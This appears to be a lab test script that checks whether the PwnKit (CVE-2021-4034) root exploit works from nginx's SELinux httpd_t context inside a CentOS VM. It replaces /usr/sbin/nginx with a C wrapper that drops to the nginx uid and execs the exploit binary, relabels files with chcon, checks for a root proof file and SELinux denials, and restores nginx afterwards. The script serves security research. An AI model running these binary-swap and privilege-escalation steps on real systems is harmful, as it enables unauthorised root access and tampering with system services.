#!/bin/bash
# vm310_selinux_probe2.sh — run INSIDE the CentOS 7.9 VM as root.
# Faithful emulation of "nginx worker RCE in httpd_t (uid 997)": replace /usr/sbin/nginx
# (httpd_exec_t) with a wrapper that drops to nginx uid/gid and runs the PwnKit PoC, then
# let systemd start it -> process gets system_u:system_r:httpd_t:s0 exactly like the worker.
echo "=== vm310_selinux_probe2 begin $(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
echo "--- unit"
grep -E "^(Type|PIDFile|ExecStart|ExecStartPre|ExecReload)=" /usr/lib/systemd/system/nginx.service
echo "--- current worker context"
ps -eo user,pid,label,args | grep -E "nginx: " | grep -v grep | head -3

echo "--- [E1b] swap /usr/sbin/nginx with uid-997 wrapper (httpd_exec_t)"
systemctl stop nginx 2>&1
cp -a /usr/sbin/nginx /usr/sbin/nginx.real
cat > /tmp/pk_httpd/fake_nginx.c <<'EOF'
#include <unistd.h>
#include <stdio.h>
int main(int argc, char **argv) {
    (void)argc; (void)argv;
    if (chdir("/tmp/pk_httpd")) { perror("chdir"); return 112; }
    if (setgid(995)) { perror("setgid"); return 111; }
    if (setuid(997)) { perror("setuid"); return 111; }
    char *a[] = {"/tmp/pk_httpd/cve-2021-4034", NULL};
    execv(a[0], a);
    perror("execv");
    return 113;
}
EOF
gcc -o /tmp/pk_httpd/fake_nginx /tmp/pk_httpd/fake_nginx.c && echo fake_build_ok
# worker-created files in /tmp carry system_u (process user) + httpd_tmp_t; match that exactly
chcon -R system_u:object_r:httpd_tmp_t:s0 /tmp/pk_httpd
ls -Z /tmp/pk_httpd | head -10
cp -f /tmp/pk_httpd/fake_nginx /usr/sbin/nginx
chcon -t httpd_exec_t /usr/sbin/nginx
ls -Z /usr/sbin/nginx
rm -f /tmp/pk_httpd/root_proof.txt
timeout 20 systemctl start nginx 2>&1 | head -5
sleep 2
echo "## proof file:"
ls -la /tmp/pk_httpd/root_proof.txt 2>&1
cat /tmp/pk_httpd/root_proof.txt 2>&1 | head -3
echo "## AVC during:"
ausearch -m avc -ts recent 2>&1 | tail -20

echo "--- restore /usr/sbin/nginx"
systemctl stop nginx 2>/dev/null
rm -f /usr/sbin/nginx
mv /usr/sbin/nginx.real /usr/sbin/nginx
restorecon -v /usr/sbin/nginx 2>&1
ls -Z /usr/sbin/nginx
systemctl start nginx 2>&1 | head -3
sleep 1.5
systemctl is-active nginx
ps -eo user,pid,label,args | grep -E "nginx" | grep -v grep
ss -lntp | grep nginx
echo "=== vm310_selinux_probe2 end ==="
